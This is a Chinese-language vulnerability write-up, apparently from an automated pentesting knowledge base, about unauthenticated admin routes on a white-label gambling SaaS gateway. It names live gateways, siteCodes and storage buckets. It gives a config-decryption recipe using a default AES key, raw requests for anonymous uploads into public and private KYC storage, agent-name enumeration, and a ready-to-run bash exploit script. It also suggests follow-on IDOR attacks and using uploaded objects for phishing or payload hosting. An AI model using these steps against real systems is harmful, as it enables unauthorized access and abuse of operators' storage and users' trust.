# 白标博彩 SaaS 多租户 /hall 网关管理命名空间未鉴权（实例：siteCode=2327 / 30086）
## —— /hall/api/backstage/upload 匿名写公开桶 + KYC_HIP 私密目录（预签名回读）+ /hall/api/agent/promote/getIpBindInfo 代理名枚举

> **去重说明（必读）**：技术点与既有条目同源，不要当成新技术点重复造轮子。
> - `hall-backstage-upload-claim-anon-public-oss-write`（id=1340）：同端点匿名上传（siteCode=1366/2288），含扩展名白名单矩阵与游客回落机理。
> - `hall-agent-promote-getipbindinfo-unauth-agentname-enum`（id=9964/1347）：getIpBindInfo 匿名枚举（1366 需 sign、2288 可省）。
> - `wg-lobby-hall-backstage-upload-*`（id=13425/13426）：WG-lobby 栈的 S3 / OSS 变体，含 KYC 私有目录跨租户写（§6/§6.1 有占位符替换读回机理与失败原因，本条不再重复）。
>
> **本条增量**：
> 1. **第三个运营方**：siteCode=2327，网关域形如 `be92be3.g-t7owmqpqmu.com`（同站 14 个镜像 api_domain），桶 `8b6ku8-2327-ppp`。
> 2. **第四个实例**：siteCode=30086（USDT 站，网关 `hngfhnfg.bghbg.com`，桶 `o323f3-30086-ppp`），同一对路由零 token / 零 sign / 零 Cookie 通 —— 跨运营方、跨币种（CNY / USDT）、跨桶，证明是堆栈级缺失。
> 3. **KYC_HIP 分支在 30086 打通**：白名单里除 claim/publicityPlaza 外，`KYC_HIP` 写 `siteadmin/private/kyc/hip/`，响应直接回 1 小时有效的 OSS4 预签名 URL，替换未渲染占位符 `{$WG_BUCKET_SITE$}` 后可匿名读回（md5 与上传文件一致）；裸路径 403。预签名 `x-oss-credential` 泄露该租户真实 AccessKey ID 与 region（30086 = cn-hongkong）。
> 4. 这两个网关对管理路由都**不要求 sign 与 json_cipher 信封**：只带 `siteCode` + `currency` 两个明文头即可写、可枚举（比 1366 门槛更低）。
> 5. 30086 上补了边界实测：非图片 416/403、业务 id 白名单外 402/4112402、`Image-Validation-Mode` 9 种取值全部无效、兄弟路由 `agent/promote/index` 回 `code:-2 体验账号无权限`（匿名被识别为体验账号，该路由确有身份门 → 差异成立）。
> 6. **入口发现链**：兄弟站点公开 `/config.json` → 上游主机 → `/cocos/config_data.json`（AES-128-ECB / `thanks,pig4cloud`）→ siteCode + api_domain 列表。

---

## 0. 前置条件

- 目标属于「Cocos Creator + Vue3/Vite 大厅 + `/hall` 统一网关 + 多租户 siteCode」的白标博彩 SaaS 栈；主站常由 OSS/S3 静态托管（对 `/hall/*` 返回 405 MethodNotAllowed），真实网关在 `config_data.json` 的 `api_domain` 里。
- **无需账号、Cookie、token、sign**（这是漏洞本体，不是「token 可伪造」）。
- 需要正确的 `siteCode` 与一个**该站启用**的币种。实例 A（2327）：CNY 通，USDT/PHP/THB 等 16 种全 `41000 币种已关闭`；实例 B（30086）：USDT 通。
- 上传必须是**合法 PNG 字节**（内容嗅探生效，纯文本改名 `.png` 不可靠），表单字段名精确为 `uploadfile`。
- 执行机有系统代理时加 `--noproxy '*'`（requests 用 `trust_env=False`），否则可能落到不同边缘或别的租户，造出假 200；请求串行 ≥2.6s 规避限流。

---

## 1. 找到网关（新目标照抄）

```bash
# a) 同栈兄弟站点常把上游信息放进公开静态 /config.json
curl -sk https://<sibling-lobby>/config.json | grep -iE 'api|host|domain'

# b) 取租户配置：AES-128-ECB，key = thanks,pig4cloud（pig4cloud 默认 key）
curl -sk https://<upstream-host>/cocos/config_data.json -o config_data.json
python3 - <<'PY'
import base64
from Crypto.Cipher import AES
from Crypto.Util.Padding import unpad
b = base64.b64decode(open('config_data.json').read().strip())
print(unpad(AES.new(b'thanks,pig4cloud', AES.MODE_ECB).decrypt(b), 16).decode())
PY
# 输出形如：{"siteCode":"2327","web_bucket_url":["https://8b6ku8-2327-ppp.oss-accelerate.aliyuncs.com/..."],
#            "api_domain":["https://<镜像域1>","https://<镜像域2>", ...]}
```

判定依据：密文 7KB 级、解密后含 `siteCode` 与 `api_domain` 数组；站点静态主域不是网关，必须换 `api_domain`。

---

## 2. 一发定性：网关挂载 + 币种开关

```http
GET /hall/api/lobby/config/getAppDownloadInfo?language=zh&platformType=5 HTTP/1.1
Host: <api_domain>
siteCode: 2327
currency: CNY
```

- 判据：200 + `success` + 响应里出现该租户桶 `8b6ku8-2327-ppp`；网关自报 `version: v2.12.0`。
- 负态：不带 `siteCode` → `41000 Failed to obtain server`；`currency` 用该站未启用的币种 → `41000 币种已关闭`。

---

## 3. 匿名写入（漏洞本体）

```http
POST /hall/api/backstage/upload HTTP/1.1
Host: <api_domain>
siteCode: 30086
currency: USDT
language: zh
platformType: 5
Upload-Business-Id: claim
Image-Validation-Mode: loose
Content-Type: multipart/form-data; boundary=----X

------X
Content-Disposition: form-data; name="uploadfile"; filename="tiny.png"
Content-Type: image/png

<70B 真实 PNG 字节>
------X--
```

```json
HTTP/1.1 200
{"code":1,"msg":"返回成功","data":{"url":"https://o323f3-30086-ppp.oss-accelerate.aliyuncs.com/claim/upload/889862416_20261118073408.736.png"}}
```

- `889862416` 是服务端为匿名请求分配的**共享游客 userIdx**（实例 A 为 `605418969`）；文件名由服务端生成 `<userIdx>_<yyyymmddHHMMSS.mmm>.<ext>`，无法自定义。
- 换 `Upload-Business-Id: publicityPlaza` → 落 `publicityplaza/upload/<userIdx>_<ts>.png`，同样 `code=1`；对象裸 key 匿名 GET → 200 `image/png`，`Content-Disposition: attachment`、`x-oss-fc-download: true`。
- 换 `Upload-Business-Id: KYC_HIP` → 落 `siteadmin/private/kyc/hip/<32hex>.png`，回预签名 URL（详见 §12）。
- 不带 `Upload-Business-Id` → `{"code":414,"msg":"上传失败"}`；`siteadmin` / `certificate` → `402 {"errorCode":4112402}` ⇒ 放行来自**业务 id 白名单分支**，不是任意前缀可写。**注意 `KYC_HIP` 是独立放行分支，虽然最终路径就在 `siteadmin/private/` 下。**

### 回读（区分「网关假成功」与「真落盘」，必做）

```bash
curl -sk --noproxy '*' -o /dev/null -D - '<上一步 data.url>'
```

判据：`HTTP/1.1 200` + `Content-Type: image/png`，无签名、无 Cookie。30086 实例回读 91B（服务端重编码并写入 pHYs），上传源为 70B —— **长度不等是正常的**，不要用长度相等当唯一判据；用 200 + `image/png` + PNG 魔数 `\x89PNG` 判定。⇒ 桶对该前缀匿名可读，等于把平台自有品牌域变成公开图床/载荷托管点。

---

## 4. 同命名空间匿名 oracle：代理名 → 内部 promoterUserIdx

```http
POST /hall/api/agent/promote/getIpBindInfo HTTP/1.1
Host: <api_domain>
siteCode: 30086
currency: USDT
language: zh
platformType: 5
Content-Type: application/json

{"agentName":"admin","channelId":0,"currency":"USDT"}
```

```json
HTTP/1.1 200
{"code":1,"data":{"promoterUserIdx":694289398,"currency":"USDT"}}
```

两态判据：

| agentName | 回显 |
|---|---|
| `admin`（存在，实例 B） | `{"code":1,"data":{"promoterUserIdx":694289398,"currency":"USDT"}}` |
| `88888`（存在，实例 A） | `{"code":1,"data":{"promoterUserIdx":206715498,"currency":"CNY"}}` |
| `zzq-nonexist-i101` / `zzq-nonexist-4426`（不存在） | `{"code":1,"msg":"返回成功","data":{}}` ← 空对象是**正常负态** |

- 实例 B 上 `ADMIN` / `Admin` 回同值（不区分大小写）。
- 本网关该路由**不需要 sign / x-request-id / x-data-mode / x-custom-referer**，明文四头 + 明文 JSON 即可（与 1366 网关需要 sign 形成对比）。
- 若带 `x-request-id`，每次探测换新值，避免网关缓存回上一次结果造成「全命中」误判。

---

## 5. 阴性对照（必做，否则结论站不住）

```bash
# a) 排除 SPA / 路由兜底
GET /hall/api/zzq-neg-i101-7781        → 404 / 36B {"error_msg":"404 Route Not Found"}

# b) 绕过业务白名单
-H 'Upload-Business-Id: siteadmin'     → 402 / {"errorCode":4112402}
-H 'Upload-Business-Id: certificate'   → 402 / {"errorCode":4112402}

# c) 内容嗅探确实在跑
x.html + text/html                     → 416 / {"errorCode":4112416}
x.svg                                  → 403（若按 image/svg+xml 提交内容，30086 回 416/4112416）

# d) 同命名空间兄弟路由有身份门（差异对照）
POST /hall/api/agent/promote/index（无 token）
  → 200 {"code":-2,"msg":"体验账号无权限，请联系客服！"}
  ⇒ 匿名请求被识别为「体验账号」，这条路由有真实身份门，而 getIpBindInfo / backstage/upload 没有。

# e) 随机 token（部分租户）
-H "token: $(uuidgen)"                 → {"code":-1,"err_code":410099,"msg":"当前设备已被登出"}
```

`Image-Validation-Mode` 是**无效变量**：loose / strict / none / skip / off / disable / 0 / 空值 / 缺头 9 种取值，配同一份 SVG 内容全部回 `416 {"errorCode":4112416,"msg":"您上传的文件格式或者文件大小不符合"}`。别把「加了这个头」当成绕过校验的撬点。

---

## 6. 边界（别过度声称）

- 写入只能落在该租户自己的桶白名单前缀（`claim/upload/`、`publicityplaza/upload/`、`siteadmin/private/kyc/hip/`）；`../`、`Upload-Dir`/`Upload-Path` 头、`dir`/`path` 表单字段都会被服务端重写或 419/402 拒绝（`sub/../../qa8917.png` 被丢弃并改名为 32hex md5 名）。
- 非图片内容被拒（416/403），**没有任意文件写、没有脚本执行落点**（同栈 WG-lobby 变体存在 MP4 只校验 ftyp 魔数的任意二进制托管，见 id=14278，本网关未复现；30086 的 MSL/MVG/SVG/元数据/OSS x-oss-process 升级路径均已证否，见 id=27901）。
- 对象强制 `Content-Disposition: attachment`，不能 inline 渲染，故无存储型 XSS。
- 匿名 `DELETE <对象URL>` → 403（桶 ACL），写进去的对象只能由运营侧删；`?list-type=2&prefix=...` 不列对象（回 SPA 首页/NoSuchKey）。
- 拿到的是「匿名可写 + 公开可读」、私有 KYC 前缀盲写与预签名回读、以及代理内部 ID，**不是后台登录态**；要拿后台会话仍需另找凭据/绕过点。
- 本类网关对管理路由不校验 sign，但**别的运营方网关会**（1366 需要 sign + json_cipher），不要把本条结论直接套到所有租户。

---

## 7. 失败时的常见原因

| 现象 | 原因 |
|---|---|
| 405 + OSS XML `MethodNotAllowed` | 打的是静态托管主域，不是 `api_domain` |
| `41000 Failed to obtain server` | 缺 `siteCode`，或 siteCode 与该 api_domain 不匹配 |
| `41000 币种已关闭` | 用了该租户未启用的 currency（2327 只有 CNY；30086 用 USDT） |
| `{"code":414,"msg":"上传失败"}` | 没带 `Upload-Business-Id`，或值不在白名单 |
| `402 {"errorCode":4112402}` | 业务 id 属于高敏分支（siteadmin / certificate），需后台身份 |
| `416 {"errorCode":4112416}` / `403` | 内容嗅探判定为非图片（x.html / x.svg / 纯文本 / 改扩展名） |
| `410099 当前设备已被登出` | 带了随机/过期 token；匿名分支要求认证头为空 |
| 上传 200 但回读 404 | 对象落在别的桶/CDN，检查 `data.url` 桶名是否与 siteCode 对应 |
| 回读长度 ≠ 上传字节数 | 服务端重编码（实例 B 70B→91B），正常；只看 200 + image/png + PNG 魔数 |
| KYC 预签名直链打不开 | ①`{$WG_BUCKET_SITE$}` 没替换成该租户真实桶域 ②JSON 里 `\u0026` 没还原成 `&` ③改动了 path 或任一 `x-oss-*` 参数 → SignatureDoesNotMatch ④换到别的桶域名 → SignatureDoesNotMatch ⑤超过 1 小时（x-oss-expires=3600）→ 需重新上传取新 URL |
| 去签名裸路径 403 | 私有 ACL 的正常表现，不是漏洞失败 |
| `data:{}` 当成接口坏 | 那是「代理名不存在」的正常负态 |
| 13 字节 403 / 头级拒绝 | 部分租户要求 `x-version` + `x-request-id`（1366/2288），补齐后重试 |
| 200 但内容像首页 | 走了系统代理落到别的边缘/CDN，加 `--noproxy '*'` |
| 连续多次后 402 / `4112402` | 限速/风控（同族 WG-lobby 网络约 5 次后触发），等待或换出口，别判定已修复 |

---

## 8. 一次性复现脚本

```bash
#!/usr/bin/env bash
# 用法: ./probe.sh https://<api_domain> <siteCode> <currency>
# 例:   ./probe.sh https://hngfhnfg.bghbg.com 30086 USDT
set -u
BASE=$1; SITE=$2; CUR=$3
H=(-H "siteCode: $SITE" -H "currency: $CUR" -H 'language: zh' -H 'platformType: 5')

echo '== 1. 网关存活'
curl -sk --noproxy '*' "${H[@]}" "$BASE/hall/api/lobby/config/getAppDownloadInfo?language=zh&platformType=5" | head -c 200; echo

echo '== 2. 匿名上传'
R=$(curl -sk --noproxy '*' -X POST "$BASE/hall/api/backstage/upload" "${H[@]}" \
      -H 'Upload-Business-Id: claim' -H 'Image-Validation-Mode: loose' \
      -F 'uploadfile=@tiny.png;type=image/png')
echo "$R"
U=$(printf '%s' "$R" | sed -n 's/.*"url":"\([^"]*\)".*/\1/p')

echo '== 3. 匿名回读'
[ -n "$U" ] && curl -sk --noproxy '*' -o /dev/null -D - "$U" | head -5

echo '== 4. KYC_HIP 私密分区（拿预签名 URL）'
curl -sk --noproxy '*' -X POST "$BASE/hall/api/backstage/upload" "${H[@]}" \
  -H 'Upload-Business-Id: KYC_HIP' -F 'uploadfile=@tiny.png;type=image/png;filename=t.png'; echo
# 手工把 {$WG_BUCKET_SITE$} 换成该租户桶域、\u0026 还原为 &，再 GET 验 200

echo '== 5. 代理枚举（含负态对照）'
for n in admin zzq-nonexist-$$; do
  curl -sk --noproxy '*' -X POST "$BASE/hall/api/agent/promote/getIpBindInfo" "${H[@]}" \
    -H 'Content-Type: application/json' \
    -d "{\"agentName\":\"$n\",\"channelId\":0,\"currency\":\"$CUR\"}"; echo
done
```

```bash
# tiny.png 最小构造（1x1 PNG，base64）
python3 -c "import base64;open('tiny.png','wb').write(base64.b64decode('iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8AAAwAB/AF/AF0kPwAAAABJRU5ErkJggg=='))"
```

---

## 9. 实测记录 A：siteCode=2327（task#34 / finding_id=149）

- 网关：`be92be3.g-t7owmqpqmu.com`（同租户 14 个 api_domain 之一），自报 `version v2.12.0`。
- 匿名身份：游客 `userIdx=605418969`；桶：`8b6ku8-2327-ppp.oss-accelerate.aliyuncs.com`。
- 写入对象：`claim/upload/605418969_20261112035309.500.png`（67B），无签名 GET → 200 + `Content-Length: 67`。
- 分支对照：`publicityPlaza` 同样 `code=1`；缺 `Upload-Business-Id` → `414`。
- oracle：`88888 → promoterUserIdx 206715498`；`zzq-nonexist-4426 → data:{}`。
- 币种矩阵：CNY 通；USDT/PHP/THB 等 16 种 → `41000 币种已关闭`。
- 入口来源：同栈兄弟站点公开 `/config.json` → 上游主机 → `/cocos/config_data.json`（AES-128-ECB / thanks,pig4cloud）。

## 10. 实测记录 B：siteCode=30086（task#1 / finding_id=5，2026-11-17~18 UTC）

- 网关（该任务已确认的真实网关）：`https://hngfhnfg.bghbg.com`，`siteCode: 30086`，币种 `USDT`。
- 匿名上传：70B 真 PNG（1x1，base64 还原）→ 200
  `{"code":1,"msg":"返回成功","data":{"url":"https://o323f3-30086-ppp.oss-accelerate.aliyuncs.com/claim/upload/889862416_20261118073408.736.png"}}`
  服务端分配共享游客 `userIdx=889862416`。
- 回读：无签名 GET → 200，`Content-Type: image/png`，91B（服务端重编码，含 pHYs）⇒ 真落盘、公开可读。
- oracle：`{"agentName":"admin"}` → `{"code":1,"data":{"promoterUserIdx":694289398,"currency":"USDT"}}`；
  `ADMIN`/`Admin` 同值；`zzq-nonexist-i101` → `{"code":1,"msg":"返回成功","data":{}}`。
- 对照：随机路由 → 404 `{"error_msg":"404 Route Not Found"}`；`Upload-Business-Id: siteadmin|certificate` → 402/4112402；
  `x.html`+`text/html` → 416/4112416；`x.svg` → 403；无 token 调 `/hall/api/agent/promote/index` → 200 `{"code":-2,"msg":"体验账号无权限，请联系客服！"}`。
- 结论：管理命名空间（backstage/upload、agent/promote/getIpBindInfo）匿名可用；但**未取得后台会话**，severity=medium。

## 11. 后续可走方向（未验证，不要当结论）

- 拿到的 `promoterUserIdx` 可作为对象标识去打代理报表 / 佣金 / 下线列表一类接口，做对象级访问控制（IDOR/BFLA）测试；代理名可从推广链接、邀请码、客服对话批量提取。
- 匿名上传得到的品牌域对象可作钓鱼/载荷托管点，评测时注意写入内容的合规边界。
- 若目标站有 `siteCode` 侧信道（如 `getPayFieldOss`、`getSysInfo`），可先匿名定租户再打本条。

---

## 12. 2026-11-18 补测：siteCode=30086 的 KYC_HIP 私密目录分支（task#1 / finding_id=226）

> 机理与读回失败原因与 `wg-lobby-hall-backstage-upload-unauth-write-private-oss-clai`（id=13426 §6/§6.1）完全同源；本节只补 30086 这一实例的坐标与回显。同一端点、同一 Host、同一套头，只是把 `Upload-Business-Id` 换成 `KYC_HIP`。

**请求**

```http
POST /hall/api/backstage/upload HTTP/1.1
Host: hngfhnfg.bghbg.com
siteCode: 30086
currency: USDT
domain: <该站站点域名>
Upload-Business-Id: KYC_HIP
Content-Type: multipart/form-data; boundary=X

--X
Content-Disposition: form-data; name="uploadfile"; filename="t.png"
Content-Type: image/png

<200x200 真实 PNG 字节，2179B>
--X--
```

**响应（AK ID 已脱敏）**

```json
HTTP/1.1 200
{"code":1,"msg":"返回成功","data":{"url":"{$WG_BUCKET_SITE$}/siteadmin/private/kyc/hip/d61ca69294f1548318d876d3f8e7562b.png?x-oss-credential=<REDACTED_AK_ID>%2F20261118%2Fcn-hongkong%2Foss%2Faliyun_v4_request\u0026x-oss-date=20261118T175737Z\u0026x-oss-expires=3600\u0026x-oss-signature=032e0f23..."}}
```

**读回（占位符替换 + JSON 转义还原，其余原样）**

```
GET https://o323f3-30086-ppp.oss-accelerate.aliyuncs.com/siteadmin/private/kyc/hip/d61ca69294f1548318d876d3f8e7562b.png?x-oss-credential=<REDACTED_AK_ID>%2F20261118%2Fcn-hongkong%2Foss%2Faliyun_v4_request&x-oss-date=20261118T175737Z&x-oss-expires=3600&x-oss-signature=032e0f23...
```

```
HTTP/1.1 200
Content-Type: image/png
Content-Length: 2179
ETag: "5E6BC3D63900FD525B52C59B54FAAC55"
Server: AliyunOSS
```

- md5(响应体) == md5(上传文件) → 内容未被篡改。
- 去签名裸路径 GET → `403 AccessDenied` / `You do not have read permission`（375B XML）→ 该前缀是 private ACL，暴露面严格限定在本次上传签发的 1 小时 URL。
- `x-oss-credential` 第一段 = 该租户真实阿里云 AccessKey ID（LTAI5t 前缀，仅 ID 无 SK）；第二段日期，第三段 **region = cn-hongkong**（30086）。可用于云账号/地域测绘，不能直接调 API。
- `?list-type=2&prefix=siteadmin/private/kyc/hip/` 回 200 但正文是 SPA 首页（不列对象）；不存在 key → 404。

**同叶 publicityPlaza 对照**

```
POST 同上，Upload-Business-Id: publicityPlaza，同一张 PNG
→ 200 {"code":1,"data":{"url":"{$WG_BUCKET_SITE$}/publicityplaza/upload/889862416_20261119015926.990.png?"}}
裸 key GET（无需签名）→ 200 / 2160 / image/png，Content-Disposition: attachment
```

**校验强度边界（同叶实测，9 种取值矩阵）**

| 提交 | 结果 |
|---|---|
| `Image-Validation-Mode`: loose / strict / none / skip / off / disable / `0` / 空值 / 缺头，配 SVG 内容 | 全部 `200/111B {"errorCode":4112416,"code":416,"msg":"您上传的文件格式或者文件大小不符合"}` |
| HTML / JS / 纯文本内容（filename=qa.png） | 416 同上 |
| `.html` / `.txt` / `.svg` 文件名（内容为真 PNG） | 416 同上 |
| 真 PNG（200x200） | code=1 |
| `sub/../../qa8917.png` 路径穿越 | 服务端丢弃并改写为 32hex md5 名 |

⇒ 服务端做「扩展名白名单 + 真实图片解码」双重校验，`Image-Validation-Mode` 是死头；对象强制 attachment，**不构成脚本驻留 / 存储型 output encoding validation / RCE**（RCE 全量否证另见 id=27901）。定级 medium：匿名图片托管 + 私密 KYC 存储滥用 + AK ID/region 泄露。

**产物（该任务执行机）**：`mode_key.json` / `up_mode_key.py`（task#1 / i8917），正控与阴性对照齐全。